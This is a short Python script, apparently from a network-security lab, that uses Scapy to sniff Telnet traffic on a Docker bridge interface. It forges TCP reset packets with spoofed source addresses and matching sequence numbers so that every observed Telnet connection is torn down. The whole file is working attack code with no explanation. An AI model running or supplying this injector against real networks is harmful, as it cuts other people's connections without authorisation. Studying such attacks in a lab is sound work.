#!/usr/bin/env python3
from scapy.all import *

def intercept_and_rst(pkt):
    if pkt.haslayer(TCP) and pkt[TCP].dport == 23:

        ip = IP(src=pkt[IP].dst, dst=pkt[IP].src)
        tcp = TCP(
            sport=pkt[TCP].dport,
            dport=pkt[TCP].sport,
            flags="R",
            seq=pkt[TCP].ack
        )
        rst_pkt = ip / tcp 
        send(rst_pkt, verbose=0)

sniff(filter="tcp port 23", iface="br-466cc6723efd", prn=intercept_and_rst)
